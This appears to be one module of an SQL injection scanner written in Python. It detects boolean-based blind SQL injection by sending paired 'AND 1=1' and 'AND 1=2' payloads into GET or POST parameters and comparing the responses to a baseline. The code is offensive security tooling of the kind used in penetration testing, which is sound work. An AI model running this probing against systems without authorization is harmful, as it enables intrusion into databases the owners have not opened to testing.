from lib.utils.logger import logger
import urllib.parse
from difflib import SequenceMatcher

class BooleanTechnique:
    def __init__(self, req_manager):
        self.req_manager = req_manager
        self.ratio = 0.95 # Similarity ratio

    def compare(self, body1, body2):
        # Quick length check first
        if abs(len(body1) - len(body2)) < 5: 
             # If lengths are super close, do deeper comparison
             # In real tools, we use more advanced text comparison algorithm (e.g. removing dynamic content)
             matcher = SequenceMatcher(None, body1, body2)
             return matcher.ratio() > self.ratio
        return False

    def check(self, point, payloads):
        # 1. Establish Baseline
        logger.info("Establishing baseline for comparison...")
        base_resp = self.run_request(point, "")
        if not base_resp:
            return False
            
        # 2. Heuristic Check (AND 1=1 vs AND 1=2)
        # We need a pair of TRUE and FALSE payloads valid for the DB context
        # For simplicity, we iterate through the list which should contain pairs or self-contained logic
        
        # We'll use a specific set for detection: 1=1 and 1=2
        # In a real tool, we iterate payloads.json. 
        # Here we assume payloads contains ["' AND 1=1--", "' AND 1=2--", ...]
        
        # Group payloads by quote type/style if possible in future
        # For now, just linear trial
        
        for payload in payloads:
            # This is a simplification. Usually we need a True/False PAIR.
            # But let's assume the user provides specific "True" payloads and we generate the "False" counterpart 
            # Or strictly use the provided list.
            
            # Let's try to infer the specific injection via the provided list
            # We strictly need:
            # - True Payload -> looks like Baseline
            # - False Payload -> looks DIFFERENT from Baseline
            
            # Generate a false payload from the true payload
            # e.g. "1=1" -> "1=2"
            false_payload = payload.replace("1=1", "1=2")
            if false_payload == payload:
                continue # Skip if we can't easily negate it

            # Request with True Payload
            resp_true = self.run_request(point, payload)
            # Request with False Payload
            resp_false = self.run_request(point, false_payload)

            if not resp_true or not resp_false:
                continue

            # Compare
            # True should be similar to Baseline
            is_true_stable = self.compare(base_resp.text, resp_true.text)
            
            # False should be DIFFERENT from Baseline
            # AND False should be DIFFERENT from True (implicit if True~=Base)
            is_false_diff = not self.compare(base_resp.text, resp_false.text)
            
            if is_true_stable and is_false_diff:
                logger.success(f"Boolean-based SQLi detected!")
                logger.data(f"Parameter: {point['param']}")
                logger.data(f"True Payload: {urllib.parse.unquote(payload)}")
                logger.data(f"False Payload: {urllib.parse.unquote(false_payload)}")
                return True

        return False

    def run_request(self, point, payload):
        # Construct the malicious request
        req_url = point["base_url"]
        
        # This is where we inject
        # Start with original value
        injected_value = point["value"] + payload
        
        if point["place"] == "GET":
            # Reconstruct Query
            # We need to preserve other params
            parsed = urllib.parse.urlparse(req_url)
            params = urllib.parse.parse_qs(parsed.query)
            
            # Update the specific param
            # Note: parse_qs returns lists, but we generally want single values for reconstruction unless specific requirement
            # We just take the first one or the original list and append
            
            # To be safe, let's just make a new params dict
            new_params = deepcopy(params) # need to import deepcopy or just copy
            new_params[point["param"]] = [injected_value] 
            
            q_string = urllib.parse.urlencode(new_params, doseq=True)
            
            # Rebuild URL
            # scheme://netloc/path?query
            new_url = urllib.parse.urlunparse((
                parsed.scheme,
                parsed.netloc,
                parsed.path,
                parsed.params,
                q_string,
                parsed.fragment
            ))
            
            return self.req_manager.send(url=new_url)
            
        elif point["place"] == "POST":
            # Update Body
            # Assume x-www-form-urlencoded
            # We already have parsed params in identifying step, but let's just raw replace or reconstruct
            # Proper way:
            parsed_data = urllib.parse.parse_qs(self.req_manager.data or "")
            parsed_data[point["param"]] = [injected_value]
            new_data = urllib.parse.urlencode(parsed_data, doseq=True)
            
            return self.req_manager.send(url=req_url, method="POST", data=new_data)
            
        return None

def deepcopy(obj):
    # Minimal helper since we don't have verify
    import copy
    return copy.deepcopy(obj)
